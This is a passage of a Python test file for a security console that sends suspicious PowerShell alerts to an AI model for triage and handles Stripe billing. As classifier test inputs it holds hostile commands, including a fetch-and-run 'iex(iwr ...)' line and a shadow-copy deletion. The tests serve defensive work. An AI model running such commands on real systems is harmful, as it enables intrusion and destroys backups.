    page = AI.get(f"/alerts/{failed_id}").text
    check(len(sent) == n + 1 and state_of(failed_id)[:2] == ("open", "") and "アプリを止めようとしましたが、止められませんでした。" in page and "失敗" in page,
          "...nor does the AI end it where the PC tried to stop it and could not")
    db_set(Alert, (Alert.id == failed_id,), status="resolved", resolution="handled", resolved_at=utcnow())
    ingest(key_ai, {**again(stop_ev), "act": 1})
    stopped_id = newest_ai_alert()
    page = AI.get(f"/alerts/{stopped_id}").text
    check(len(sent) == n + 2 and sent[-1].get("stopped") is True and state_of(stopped_id) == ("resolved", "ai_danger", None) and told() == "0",
          "dangerous, and the PC had stopped it: the AI is told so (a reading of its own), and ends it")
    check((heard(stopped_id, 3), heard(stopped_id, 2), heard(unsure_id, 3)) == (["d"], ["h"], ["h"]), "the PC hears which it was; one of a version before hears the nearest it knows")
    way_li = re.findall(r'<li class="(\w+)"><span class="nd">.*?<b>(.*?)</b>', page, re.S)
    check([x[0] for x in way_li] == ["blk"] * 5 and [x[1] for x in way_li] == ["検出", "ブロック", "送信", "AI が確認", "対応済み"]
          and "危険と判断、停止済み" in page and "アプリは sheepdog がすでに止めていたので、対応済みにしました" in page
          and "アプリを、起動した直後に止めました。" in page and "問題なし</b>" not in page,
          "its page shows the stop as a step of its own, all in red, and never says 「問題なし」")
    answer = {"verdict": "safe", "summary": "決まった集計です。", "reasons": [], "steps": [], "partial": False}
    ingest(key_ai, {**packed("Get-Date", rule="office_child_script"), "act": 1})
    page = AI.get(f"/alerts/{newest_ai_alert()}").text
    check(state_of(newest_ai_alert())[:2] == ("resolved", "ai") and "危険は見つかりませんでした" in page and "<b>対応済み</b>" in page,
          "stopped, and read as an ordinary operation: 「対応済み」, for something was stopped")
    check(post(AI, f"/alerts/{stopped_id}/reopen", f"/alerts/{stopped_id}") is not None and state_of(stopped_id)[:2] == ("open", "kept"), "what the AI ended as dangerous can be put back too")
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=0)
    db_set(Alert, (Alert.tenant_id == ai_tid,), status="resolved", resolution="handled", resolved_at=utcnow())

    # --- a kind of command the readings called "safe" three times in a row is settled by itself after that
    # (app/known.py): a tool that packs every command up does it all day, each time with another command
    from app.models import KnownShape as _KS, ShapeTenant as _ST  # noqa: E402
    CURSOR = "C:\\Users\\suzuki\\AppData\\Local\\Programs\\cursor\\Cursor.exe"
    def by_cursor(script, rule="ps_encoded", level="medium"):
        return alert(rule, "t", level, **by_claude(parent=CURSOR, psigner="Anysphere, Inc.", CommandLine="pwsh -NoProfile -EncodedCommand " + enc16(script)))
    def kind_of_cursor():
        with SessionLocal() as s:
            row = s.query(_KS).filter(_KS.name == KN0.ANY, _KS.starter_name == "cursor.exe", _KS.rule_id == "ps_encoded").first()
            st = s.query(_ST).filter(_ST.shape_id == row.id, _ST.tenant_id == ai_tid).first() if row else None
            return None if st is None else (st.fine_ai, st.bad, st.until is not None, row.seen)
    def last_ai(n=1):
        with SessionLocal() as s:
            return [(a.status, a.resolution, a.resolve_note) for a in s.query(Alert).filter(Alert.tenant_id == ai_tid).order_by(Alert.id.desc()).limit(n)][::-1]
    answer = {"verdict": "safe", "summary": "フォルダの中身を見るだけの命令です。", "reasons": [], "steps": [], "partial": False}
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=40)        # the month's readings are used up by now: these are bought ones
    n = len(sent)
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work1"))
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work2"))
    check(len(sent) == n + 2 and [x[:2] for x in last_ai(2)] == [("resolved", "ai")] * 2 and kind_of_cursor() == (2, 0, False, 2),
          "two commands of one kind, each read and called \"safe\": each is closed on its own reading, and the kind is not settled by itself yet")
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work3"))
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work4"), by_cursor("git status"))
    check(len(sent) == n + 3 and last_ai(3) == [("resolved", "ai", last_ai(3)[0][2])] + [("resolved", "known", KN0.NOTE_AI)] * 2
          and kind_of_cursor() == (3, 0, True, 5) and told() == "0",
          "the third in a row: from then on a calm command of that kind is stored as settled, with no reading and nobody pressing anything")
    ingest(key_ai, by_cursor(CRADLE))
    check(len(sent) == n + 4 and last_ai()[0][:2] == ("resolved", "ai") and kind_of_cursor()[3] == 5,
          "a command of the same pair that fetches and runs is not of the kind: it is read by itself")
    with SessionLocal() as s:       # the week is over
        s.query(_ST).filter(_ST.tenant_id == ai_tid, _ST.shape_id.in_([r.id for r in s.query(_KS).filter(_KS.name == KN0.ANY, _KS.starter_name == "cursor.exe")])
                            ).update({_ST.until: utcnow() - dt.timedelta(minutes=1)}, synchronize_session=False)
        s.commit()
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work5"))
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work6"))
    check(len(sent) == n + 5 and last_ai(2) == [("resolved", "ai", last_ai(2)[0][2]), ("resolved", "known", KN0.NOTE_AI)] and kind_of_cursor()[0] == 4,
          "after a week the next one is read again, and \"safe\" carries the kind on")
    with SessionLocal() as s:
        s.query(_ST).filter(_ST.tenant_id == ai_tid).update({_ST.until: utcnow() - dt.timedelta(minutes=1)}, synchronize_session=False)
        s.commit()
    answer = {"verdict": "check", "summary": "何のための命令か、記録からは分かりません。", "reasons": [], "steps": ["使っている人に確かめてください。"], "partial": False}
    ingest(key_ai, by_cursor("Get-ChildItem C:\\work7"))
    check(len(sent) == n + 6 and last_ai()[0][:2] == ("resolved", "ai_unsure") and kind_of_cursor()[:3] == (0, 0, False),
          "a reading that does not say \"safe\": the count starts again")
    odd = newest_ai_alert()
    post(AI, f"/alerts/{odd}/reopen", f"/alerts/{odd}")
    post(AI, f"/alerts/{odd}/resolve", f"/alerts/{odd}", resolution="handled")
    answer = {"verdict": "safe", "summary": "x", "reasons": [], "steps": [], "partial": False}
    for i in range(4):
        ingest(key_ai, by_cursor(f"Get-ChildItem C:\\again{i}"))
    check(kind_of_cursor()[:2] == (4, 1) and [x[:2] for x in last_ai(4)] == [("resolved", "ai")] * 4 and len(sent) == n + 10,
          "a person said one of the kind was bad: in that organization the kind is never settled by itself again (each one is read)")
    db_set(Alert, (Alert.tenant_id == ai_tid,), status="resolved", resolution="handled", resolved_at=utcnow())

    # --- a long command (an agent from 1.0.2.27 on sends all of it): what is sent to be read has a limit,
    # and a reading of less than all of it settles nothing, whatever it says of itself
    def long_one(command, rule):
        return alert(rule, "t", "medium", **by_claude(parent=CURSOR, psigner="Anysphere, Inc.", CommandLine=command, CommandLineCut="false"))
    n = len(sent)
    ingest(key_ai, long_one("pwsh -NoProfile -EncodedCommand " + enc16("Write-Output 'step'; " * 300 + "Get-Date"), "ps_long_a"))
    part = [p for p in sent[-1]["decoded"] if p["text"].startswith("Write-Output")][0]
    check(len(sent) == n + 1 and part["text"].endswith("Get-Date") and part["cut"] is False and "event_cut" not in sent[-1]
          and last_ai()[0][:2] == ("resolved", "ai"),
          "a command of 6,000 letters, sent whole by the PC: all of it is read, and \"safe\" closes it")
    ingest(key_ai, long_one("pwsh -NoProfile -EncodedCommand " + enc16("Write-Output 'step'; " * 800 + "Get-Date"), "ps_long_b"))
    part = [p for p in sent[-1]["decoded"] if p["text"].startswith("Write-Output")][0]
    check(len(sent) == n + 2 and len(part["text"]) == ai.MAX_FIELD and part["cut"] is True and last_ai()[0][:2] == ("open", ""),
          "one of 16,800 letters: what is sent stops at the limit and says so, and a reading of that settles nothing")
    ingest(key_ai, long_one("pwsh -NoProfile -Command \"" + "Write-Output 'step'; " * 800 + "\"", "ps_long_c"))
    check(len(sent) == n + 3 and sent[-1]["event_cut"] == ["CommandLine"] and len(sent[-1]["event"]["CommandLine"]) == ai.MAX_FIELD
          and last_ai()[0][:2] == ("open", ""),
          "...the same for a long command that is not packed")
    cut_511 = ("pwsh -NoProfile -EncodedCommand " + enc16("Write-Output 'step'; " * 300))[:511]
    ingest(key_ai, alert("ps_long_d", "t", "medium", **by_claude(parent=CURSOR, psigner="Anysphere, Inc.", CommandLine=cut_511)))
    check(len(sent) == n + 4 and any(p["cut"] for p in sent[-1]["decoded"]) and last_ai()[0][:2] == ("open", ""),
          "...and for the beginning an older agent sends: read, but not closed on that")
    db_set(Alert, (Alert.tenant_id == ai_tid,), status="resolved", resolution="handled", resolved_at=utcnow())
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=0)

    # --- switched off again: nothing more is sent
    n = len(sent)
    post(AI, "/settings/ai", "/settings?s=ai", use="0")
    answer = {"verdict": "safe", "summary": "x", "reasons": [], "steps": [], "partial": False}
    ingest(key_ai, packed("Get-Process", rule="ai_off_rule"))
    post(AI, f"/alerts/{newest_ai_alert()}/ai", f"/alerts/{newest_ai_alert()}")
    check(len(sent) == n and "AI による分析は使っていません" in AI.get("/settings?s=ai").text, "switched off: nothing more is sent")

    # --- the names that are taken out
    m = ai.Mask(pcs=("WIN-ACCT-07",), org="Acme Welfare", domains=("acme-welfare.example", "gmail.com"))
    texts = ['"C:\\Users\\Hanako Sato\\AppData\\Local\\x.exe" --profile C:/Users/k.tanaka/a --home /home/suzuki/.ssh --last C:\\Users\\endo',
             "net use \\\\fs01.acme-welfare.example\\共有 /user:ACME\\k.tanaka & copy a \\\\203.0.113.9\\c$\\a & ping WIN-ACCT-07",
             "mail hanako.sato@acme-welfare.example someone@gmail.com git@github.com:org/repo.git S-1-5-21-1111111111-2222222222-3333333333-1001",
             "C:\\Users\\Public\\a.exe C:\\Users\\k.tanaka\\OneDrive - Acme Welfare\\予算.xlsx https://intranet.acme-welfare.example/x https://gmail.com/"]
    for t in texts:
        m.learn(t)
    masked = "\n".join(m.apply(t) for t in texts)
    check(all(w not in masked for w in ("Hanako", "tanaka", "suzuki", "endo", "fs01", "acme-welfare", "Acme Welfare", "WIN-ACCT-07", "someone@", "1111111111"))
          and all(w in masked for w in ("C:\\Users\\user1\\AppData", "C:/Users/user2/a", "/home/user3/.ssh", "C:\\Users\\user4", "ACME\\user2", "\\\\server1\\共有",
                                         "\\\\203.0.113.9\\c$", "PC1", "git@github.com:org/repo.git", "S-1-5-21-(略)-1001", "C:\\Users\\Public\\a.exe",
                                         "OneDrive - (団体名)\\予算.xlsx", "https://(団体のドメイン)/x", "https://gmail.com/")),
          "people, PCs, servers, mail addresses, the organization and its domain are replaced; an outside address, a public folder, a public mail service are not")

    # --- the request itself (the SDK stood in for: nothing goes over the network in this test)
    ai.call = real_call
    asked = []
    reply = types.SimpleNamespace(stop_reason="end_turn", model="claude-opus-5-6", usage=types.SimpleNamespace(input_tokens=900, output_tokens=210),
                                  content=[types.SimpleNamespace(type="thinking", thinking=""), types.SimpleNamespace(type="text", text=jsonlib.dumps(answer))])
    sdk = types.ModuleType("anthropic")
    for name in ("AnthropicError", "APIStatusError", "AuthenticationError", "PermissionDeniedError", "RateLimitError", "APIConnectionError", "InternalServerError"):
        setattr(sdk, name, type(name, (Exception,), {}))

    def create(**kw):
        asked.append(kw)
        if isinstance(reply, Exception):
            raise reply
        return reply
    sdk.Anthropic = lambda **kw: types.SimpleNamespace(beta=types.SimpleNamespace(messages=types.SimpleNamespace(create=create)))
    real_sdk = sys.modules.get("anthropic")
    sys.modules["anthropic"] = sdk
    try:
        settings.ai_model = "claude-opus-5-6"
        got = ai.call(sent[0])
        kw = asked[-1]
        check(got == {"data": answer, "model": "claude-opus-5-6", "tokens_in": 900, "tokens_out": 210} and kw["model"] == "claude-opus-5-6"
              and kw["system"] == ai.SYSTEM and jsonlib.loads(kw["messages"][0]["content"]) == sent[0] and len(kw["messages"]) == 1
              and kw["output_config"]["format"] == {"type": "json_schema", "schema": ai.SCHEMA} and "tools" not in kw and "thinking" not in kw,
              "the request: the fixed instructions, the record as data in one message, an answer of a fixed form, no tools")
        check(kw["fallbacks"] == "default" and kw["betas"] == ["server-side-fallback-2026-07-01"], "a declined request is handed to the model Anthropic names for it")
        settings.ai_model = "claude-haiku-5-5"
        ai.call(sent[0])
        check("fallbacks" not in asked[-1] and "betas" not in asked[-1], "...except on Haiku, which has no such hand-over")

        def fails(with_reply):
            global reply
            reply = with_reply
            try:
                ai.call(sent[0])
            except ai.Failed as e:
                return e.code
            return None
        ok_reply = reply
        check([fails(types.SimpleNamespace(stop_reason=why, content=[], model="m", usage=None)) for why in ("refusal", "max_tokens", "schema_enforcement_failed")]
              == ["refused", "output", "output"], "a refusal and a cut-off answer are not read as an answer")
        check([fails(e) for e in (sdk.AuthenticationError(), sdk.RateLimitError(), sdk.APIConnectionError(),
                                  TypeError("Could not resolve authentication method. Expected one of api_key"), TypeError("unexpected keyword argument 'fallbacks'"))]
              == ["auth", "busy", "busy", "auth", "sdk"], "no key, a busy service, an SDK too old: each is told apart")
        reply = ok_reply

        # --- who reads it: chosen by what there is to read
        settings.ai_model = ""

        def of(level="medium", cmd="", layers=(), unreadable=False):
            return {"rule": {"level": level}, "event": {"CommandLine": cmd}, "unreadable": unreadable,
                    "decoded": [{"text": t, "cut": cut, "what_was_undone": how} for t, cut, how in layers]}

        def tiers(*bodies):
            return [ai.weigh(b)["tier"] for b in bodies]

        plain = of(cmd="powershell -enc [packed]", layers=[("Get-ChildItem C:\\src | Select-Object Name", False, decode.HOW_ENC)])
        cradle = [(CRADLE, False, decode.HOW_ENC)]
        check(tiers(plain, of(cmd="powershell -ExecutionPolicy Bypass -File build.ps1"), of(cmd="curl https://registry.example/x -o x.tgz"),
                    of(cmd="node " + "a " * 2000)) == ["light"] * 4,
              "a plain command of the 確認 kind, also a long one or one that fetches a file, is read by the cheapest model")
        check(tiers(of(layers=cradle), of("high", cmd='"C:\\Users\\user1\\Downloads\\請求書.pdf.exe"'), of(unreadable=True), of("critical", cmd="whoami"))
              == ["standard"] * 4, "重要, a part that stays unreadable, or fetching and running: the middle model")
        check(tiers(of("high", layers=cradle), of(cmd="iex(iwr http://x/a)", unreadable=True), of("critical", cmd="vssadmin delete shadows /all /quiet"),
                    of("high", layers=[("Write-Host", True, decode.HOW_B64)]), of("high", layers=[("(exe)", False, decode.HOW_EXE)]),
                    of("high", layers=[("a", False, decode.HOW_B64), ("b", False, decode.HOW_ZIP)]), sent[0]) == ["deep"] * 7,
              "重要 together with fetching and running, with a part cut or unreadable, a program hidden inside, packing in packing: the most able model")
        asked[:] = []
        ai.call(plain), ai.call(of(layers=cradle)), ai.call(of("high", layers=cradle))
        check([k["model"] for k in asked] == ["claude-haiku-5-5", "claude-opus-5-6", "claude-opus-5-6"]
              and "fallbacks" not in asked[0] and asked[1]["fallbacks"] == asked[2]["fallbacks"] == "default",
              "the request goes to the model chosen for its content: the cheapest for the plain, the most able from the middle up")
        middle, settings.ai_model_standard = settings.ai_model_standard, "claude-sonnet-5-6"
        asked[:] = []
        ai.call(plain), ai.call(of(layers=cradle)), ai.call(of("high", layers=cradle))
        settings.ai_model_standard = middle
        check([k["model"] for k in asked] == ["claude-haiku-5-5", "claude-sonnet-5-6", "claude-opus-5-6"],
              "the operator can give the middle its own model again")
        declined = types.SimpleNamespace(stop_reason="refusal", content=[], model="m", usage=None)

        def create_picky(**kw):
            asked.append(kw)
            return declined if kw["model"].startswith("claude-haiku") else ok_reply
        sdk.Anthropic = lambda **kw: types.SimpleNamespace(beta=types.SimpleNamespace(messages=types.SimpleNamespace(create=create_picky)))
        asked[:] = []
        got = ai.call(plain)
        check([k["model"] for k in asked] == ["claude-haiku-5-5", "claude-opus-5-6"] and got["data"] == answer,
              "when the cheapest model declines, the middle one is asked (the cheapest has nobody to hand the request to)")
        settings.ai_model = "claude-haiku-5-5"
        asked[:] = []
        check(fails(declined) == "refused" and len(asked) == 1 and ai.pick(of("critical", layers=cradle)) == "claude-haiku-5-5",
              "where the operator has set one model for everything, that model reads everything and nobody else is asked")
        settings.ai_model = ""
    finally:
        if real_sdk is None:
            sys.modules.pop("anthropic", None)
        else:
            sys.modules["anthropic"] = real_sdk
finally:
    ai.call = real_call
    settings.ai_tenants, settings.ai_per_pc, settings.ai_min, settings.ai_model = keep_ai

# ------------------------------------------------------------------ paying for the plan (app/billing.py, routes/pay.py)
import hmac  # noqa: E402
from app import billing  # noqa: E402
from app.models import Billing, Checkout  # noqa: E402

stripe_log = []     # every request that would have gone to Stripe: (method, path, fields, idempotency key)
stripe = {"sessions": {}, "subs": {}, "invoices": [], "fail": None, "url": None, "prices": {
    "price_pc": {"id": "price_pc", "unit_amount": 300, "currency": "jpy", "active": True, "tax_behavior": "inclusive",
                 "recurring": {"interval": "month", "interval_count": 1}},
    "price_pts": {"id": "price_pts", "unit_amount": 500, "currency": "jpy", "active": True, "tax_behavior": "inclusive", "recurring": None}}}


def fake_stripe(method, path, fields=None, idem="", timeout=None):
    fields = dict(fields or {})
    stripe_log.append((method, path, fields, idem))
    if stripe["fail"]:
        raise billing.Failed(stripe["fail"])
    part = path.split("/")
    if part[0] == "prices":
        return stripe["prices"][part[1]]
    if path == "checkout/sessions":
        sid = f"cs_test_{len(stripe['sessions']) + 1}"
        stripe["sessions"][sid] = {
            "id": sid, "object": "checkout.session", "mode": fields["mode"], "status": "open", "payment_status": "unpaid",
            "url": stripe["url"] or f"https://checkout.stripe.com/c/pay/{sid}", "client_reference_id": fields["client_reference_id"],
            "customer": fields.get("customer"), "subscription": None, "n": int(fields["line_items[0][quantity]"])}
        return stripe["sessions"][sid]
    if part[0] == "checkout":
        return stripe["sessions"][part[2]]
    if part[0] == "subscriptions":
        return stripe["subs"][part[1]]
    if part[0] == "subscription_items":
        for sub in stripe["subs"].values():
            for item in sub["items"]["data"]:
                if item["id"] == part[1]:
                    item["quantity"] = int(fields["quantity"])
        return {"id": part[1]}
    if path == "billing_portal/sessions":
        return {"url": "https://billing.stripe.com/p/session/test_1"}
    if path == "invoices":       # whatever is put there, also what Stripe would never answer with
        return {"object": "list", "data": list(stripe["invoices"])}
    raise AssertionError(path)


def paid_at_stripe(sid, sub_id=None, status="paid"):
    """What Stripe has once the person has paid on its page."""
    s = stripe["sessions"][sid]
    s.update(status="complete", payment_status=status, customer=s["customer"] or "cus_T1")
    if s["mode"] == "subscription":
        sub_id = sub_id or "sub_" + sid[8:]
        stripe["subs"][sub_id] = {"id": sub_id, "customer": s["customer"], "status": "active", "cancel_at_period_end": False,
                                  "cancel_at": None, "items": {"data": [
                                      {"id": "si_" + sub_id[4:], "quantity": s["n"], "price": {"id": "price_pc"},
                                       "current_period_end": 1801000000}]}}
        s["subscription"] = sub_id
    return s


def hook(kind, obj, secret="whsec_test", at=None, raw=None, sig=None):
    body = raw if raw is not None else _json.dumps({"id": "evt_1", "type": kind, "data": {"object": obj}}).encode()
    t = str(int(at or time.time()))
    v1 = sig or hmac.new(secret.encode(), t.encode() + b"." + body, hashlib.sha256).hexdigest()
    return TestClient(app).post("/stripe/webhook", content=body, headers={"Stripe-Signature": f"t={t},v1={v1}"})


def bill(tid=None):
    with SessionLocal() as s:
        return s.query(Billing).filter(Billing.tenant_id == (tid or ai_tid)).first()


def checkouts(**where):
    with SessionLocal() as s:
        return s.query(Checkout).filter(Checkout.tenant_id == ai_tid).filter_by(**where).order_by(Checkout.id).all()


def points_now():
    with SessionLocal() as s:
        return s.get(Tenant, ai_tid).ai_points


def may_use_ai():
    with SessionLocal() as s:
        return ai.offered(s, ai_tid)


def month_readings():
    with SessionLocal() as s:
        return ai.included(s, ai_tid)


def pay_post(client, path, **data):
    ratelimit._buckets.clear()
    return post(client, path, "/settings?s=plan", **data)


def stripe_posts():
    return [c for c in stripe_log if c[0] == "POST"]


def plan_page(client=None, back=False, t=None):
    """What Settings -> Plan says. `t`: one of its tabs ("" is the first, "points", "ticket",
    "hist"); None: the plan, buying readings and the voucher one after another (the page said
    them on one sheet before it had tabs, and most checks ask only whether a sentence is said)."""
    ratelimit._buckets.clear()
    c = client or AI
    first = visible(c.get(PLAN + ("&t=" + t if t else "") + ("&back=1" if back else "")).text)
    return first if t is not None else first + "".join(visible(c.get(PLAN + "&t=" + k).text) for k in ("points", "ticket"))


PLAN = "/settings?s=plan"
check(settings.points_per_pack == 100, "one pack of readings is 100 unless the operator sets another number")
keep_pay = (settings.stripe_key, settings.stripe_webhook_secret, settings.stripe_price_pc, settings.stripe_price_points,
            settings.points_per_pack, settings.ai_tenants, settings.ai_per_pc, settings.ai_min)
real_stripe, billing.call = billing.call, fake_stripe
try:
    settings.ai_tenants, settings.ai_per_pc, settings.ai_min = "", 10, 30
    db_set(Tenant, [Tenant.id == ai_tid], ai_on=1, ai_points=0)

    # --- the operator sells nothing: no page speaks of money, nothing is asked of Stripe
    settings.stripe_key = settings.stripe_webhook_secret = settings.stripe_price_pc = settings.stripe_price_points = ""
    r = AI.get(PLAN)
    check("料金プラン" not in r.text and "stripe.com" not in r.headers["content-security-policy"] and not may_use_ai(),
          "where the operator has not set Stripe up, the settings have no 料金プラン and the page allows no form to leave")
    check(pay_post(AI, "/settings/plan/start").headers["location"] == "/settings"
          and hook("checkout.session.completed", {}).status_code == 404 and not stripe_log and bill() is None,
          "...and neither the button's address nor the address for Stripe's messages does anything")
    check("標準プラン" not in AI.get("/").text and "標準プラン" not in AI.get(f"/alerts/{newest_ai_alert()}").text,
          "...and no page says what a plan would do: there is no plan to be had here")

    # --- the signature of a message
    body, now_s = b'{"id":"evt_1"}', 1_800_000_000

    def sig_of(b, t, secret="whsec_test"):
        return hmac.new(secret.encode(), str(t).encode() + b"." + b, hashlib.sha256).hexdigest()

    good = sig_of(body, now_s)
    check(billing.signed(body, f"t={now_s},v1={good}", "whsec_test", now_s + 10)
          and billing.signed(body, f"t={now_s},v0=abc,v1={'0' * 64}, v1={good},future=1", "whsec_test", now_s),
          "a message signed with the endpoint's secret is taken, also when the header carries a second signature and unknown parts")
    check(not billing.signed(body + b" ", f"t={now_s},v1={good}", "whsec_test", now_s)
          and not billing.signed(body, f"t={now_s},v1={good}", "whsec_other", now_s)
          and not billing.signed(body, f"t={now_s + 1},v1={good}", "whsec_test", now_s)
          and not billing.signed(body, f"t={now_s},v1={good}", "whsec_test", now_s + 301)
          and not billing.signed(body, f"t={now_s},v1={good}", "whsec_test", now_s - 301)
          and not billing.signed(body, f"t={now_s},v0={good}", "whsec_test", now_s)
          and not billing.signed(body, f"t={now_s},v1={good}", "", now_s)
          and not any(billing.signed(body, h, "whsec_test", now_s)
                      for h in ("", "v1=" + good, "t=,v1=" + good, f"t={now_s}", "t=x,v1=é", "t=１,v1=" + good)),
          "a changed body, another secret, another time, an old or far-off time, the test scheme alone, no secret, a broken header: not taken")

    # --- set up: the page shows what Stripe charges, and who may press
    settings.stripe_key, settings.stripe_webhook_secret = "rk_test_smoke", "whsec_test"
    settings.stripe_price_pc, settings.stripe_price_points, settings.points_per_pack = "price_pc", "price_pts", 100
    billing._prices.clear()
    keep_env = (settings.is_prod, settings.public_url)
    settings.is_prod, settings.public_url = True, ""
    check(not billing.ready(), "in production nothing is sold until the console's own address is set (Stripe must send people back to it)")
    settings.is_prod, settings.public_url = keep_env
    r = AI.get(PLAN)
    page = visible(r.text)
    check("料金プラン" in page and "無料で使っています" in page and "パソコン 1 台につき、月 300 円 (税込)" in page
          and "2 台 (合計で月 600 円 (税込))" in page and "月に 30 回まで" in page and "標準プランを申し込む" in r.text,
          "the owner sees the plan: the amount Stripe has for one PC, for how many PCs, what it gives, and the button")
    check("form-action 'self' https://checkout.stripe.com https://billing.stripe.com;" in r.headers["content-security-policy"],
          "where the plan is sold, a form may lead to Stripe's two pages and nowhere else")
    check("Stripe に送らないもの</dt><dd>組織の名前と、この画面を使う人のメールアドレス" in r.text and "sheepdog のサーバを通らず、保存もしません" in r.text
          and "決済会社 Stripe のページで行います" in page and "Stripe に送らないもの" not in page,
          "the page says where the card is typed; what Stripe is given and what it is not is one fold away")
    check(not may_use_ai() and "AI による分析</b>" not in r.text, "looking is not paying: the AI is still not offered")

    # --- what the plan would do, said to an organization that uses sheepdog without paying
    home_free = AI.get("/").text
    one = AI.get(f"/alerts/{newest_ai_alert()}").text
    check('class="card invite"' in home_free and "標準プランなら、AI が" in visible(home_free) and 'href="/settings?s=plan">標準プランを見る</a>' in home_free
          and ("対応待ちが" in visible(home_free)) != ("いまは無料で使っています" in visible(home_free)),
          "the owner of an organization that does not pay sees on the first page what the plan adds, and the way to it")
    check('class="aibox invite"' in one and "標準プランなら、この動きを AI が分析し" in visible(one)
          and 'href="/settings?s=plan">標準プランを見る</a>' in one and "AI が読んだ結果" not in one,
          "...and on the page of an お知らせ, where a reading would stand")
    check(not any(w in visible(home_free) + visible(one) for w in ("最新の保護", "保護が受けられ", "守られません", "危険です")),
          "what is said is what the plan adds (the readings): nothing about being less protected without it, which would not be true")

    # --- one person's own PCs (「個人で使う」): the PC's page is where that person is told
    solo_key = TestClient(app).post("/api/v1/enroll", json={"token": make_token(AI), "hostname": "WIN-SOLO"}).json()["agent_key"]
    def solo_beat():
        return TestClient(app).post("/api/v1/heartbeat", headers={"Authorization": f"Bearer {solo_key}"}, json={"version": "1.0.2.22"}).json()
    hb = solo_beat()
    check(hb["solo"] == "0" and hb["ai_invite"] == "0", "an organization's PC is not told about the plan: its people are not the ones who decide")
    post(AI, "/settings/use", "/settings?s=staff", use="solo")
    hb = solo_beat()
    check(hb["solo"] == "1" and hb["ai_invite"] == "1" and hb["contact_name"] == "" and "notice" not in hb,
          "a PC of someone who uses it alone hears so, and that the plan is there to be had; there is no contact to name")
    check("ご自分で 1 件ずつ" in AI.get("/").text or "対応待ちが" in AI.get("/").text, "...and the first page of the console speaks to that one person")
    post(AI, "/settings/use", "/settings?s=staff", use="org")
    check(solo_beat()["solo"] == "0", "back to an organization: the PC hears that too")
    with SessionLocal() as s:       # (the PC was only here for this: the checks below count this organization's PCs)
        s.query(Agent).filter(Agent.hostname == "WIN-SOLO").delete()
        s.commit()

    PV = AV      # the viewer of this organization, from the checks of the AI above
    PM, _ = join(invite(AI, "admin@hitsuji.example", "admin"), "管理する人", "password-PM1")
    stripe_log.clear()
    pv = PV.get(PLAN).text
    check("料金プラン" in pv and 'action="/settings/plan/' not in pv and "代表の管理者だけができます" in pv
          and all(pay_post(c, "/settings/plan/start").headers["location"] == PLAN for c in (PV, PM))
          and not stripe_posts() and not checkouts(),
          "a viewer and an admin see the plan but cannot buy: money is the owner's")
    check(all('class="card invite"' in c.get("/").text and "標準プランを見る" not in c.get("/").text
              and "申し込みは、代表の管理者ができます" in c.get("/").text for c in (PV, PM)),
          "...and on the first page they are told who can: no button that would lead them nowhere")
    ratelimit._buckets.clear()
    check(AI.post("/settings/plan/start", data={"csrf": "x"}, follow_redirects=False).headers["location"] == PLAN and not stripe_posts(),
          "without the CSRF word nothing is started")

    # --- going to pay: what Stripe is told
    r = pay_post(AI, "/settings/plan/start")
    sent_to_stripe = stripe_posts()[-1]
    f = sent_to_stripe[2]
    co = checkouts()[-1]
    check(r.status_code == 303 and r.headers["location"] == "https://checkout.stripe.com/c/pay/cs_test_1"
          and sent_to_stripe[1] == "checkout/sessions" and f["mode"] == "subscription" and f["line_items[0][price]"] == "price_pc"
          and f["line_items[0][quantity]"] == 2 and f["locale"] == "ja",
          "the owner is sent to Stripe's page, for the plan and as many PCs as are registered")
    check(set(f) == {"mode", "line_items[0][price]", "line_items[0][quantity]", "client_reference_id", "locale", "success_url", "cancel_url"}
          and bool(re.fullmatch(r"[0-9a-f]{32}", f["client_reference_id"])) and f["client_reference_id"] == co.token
          and f["success_url"].endswith("/settings?s=plan&back=1") and sent_to_stripe[3] == "co-" + co.token
          and not any(w in _json.dumps(f, ensure_ascii=False) for w in ("hitsuji", "ひつじ", "owner@", "HITSUJI", "山田")),
          "Stripe is told a random word and nothing else of ours: no number or name of the organization, no mail address")
    check(co.state == "pending" and co.kind == "plan" and co.session_id == "cs_test_1" and not may_use_ai()
          and "支払いの結果を確認しています" in plan_page(back=True) and "支払いの結果を確認しています" not in plan_page(),
          "going to Stripe's page buys nothing; coming back before the payment is through says that it is being looked at")

    # --- Stripe's answer is not trusted with where a person goes, and its trouble is said in plain words
    stripe["url"] = "https://checkout.stripe.com/c/pay/cs_test_x#fidkdWxOYHwnPyd1blpxYHZxWjA0S2%2Fx"
    check(pay_post(AI, "/settings/plan/start").headers["location"] == stripe["url"],
          "the address of Stripe's page is passed on whole, with the part after # that the page needs")
    db_set(Checkout, [Checkout.tenant_id == ai_tid, Checkout.session_id != "cs_test_1"], state="expired")
    stripe["url"] = "https://checkout.stripe.com.evil.example/c/pay/x"
    r = pay_post(AI, "/settings/plan/start")
    check(r.headers["location"] == PLAN and checkouts()[-1].state == "failed" and "想定していない答え" in plan_page(),
          "an address that is not Stripe's own page is not followed")
    stripe["url"], stripe["fail"] = None, "busy"
    r = pay_post(AI, "/settings/plan/start")
    check(r.headers["location"] == PLAN and checkouts()[-1].state == "failed" and "少し待って、もう一度お試しください" in plan_page(),
          "when Stripe cannot be reached the owner is told so, and nothing is left half done")
    stripe["fail"] = None
    ratelimit._buckets.clear()
    limited = [post(AI, "/settings/plan/portal", PLAN).headers["location"] for _ in range(11)]
    check(limited[-1] == PLAN and "1 分ほど待って" in AI.get(PLAN).text, "the buttons cannot be pressed without end")

    # --- Stripe tells us: only a signed message counts
    session = paid_at_stripe("cs_test_1")
    n_before = len(stripe_log)
    check(hook("checkout.session.completed", session, secret="whsec_wrong").status_code == 400
          and hook("checkout.session.completed", session, at=time.time() - 3600).status_code == 400
          and hook("checkout.session.completed", session, sig="0" * 64).status_code == 400
          and TestClient(app).post("/stripe/webhook", content=b"{}").status_code == 400
          and hook("", {}, raw=b"not json").status_code == 400 and hook("", {}, raw=b"[1]").status_code == 400
          and hook("", {}, raw=b"x" * 1_100_000).status_code == 413
          and not may_use_ai() and len(stripe_log) == n_before,
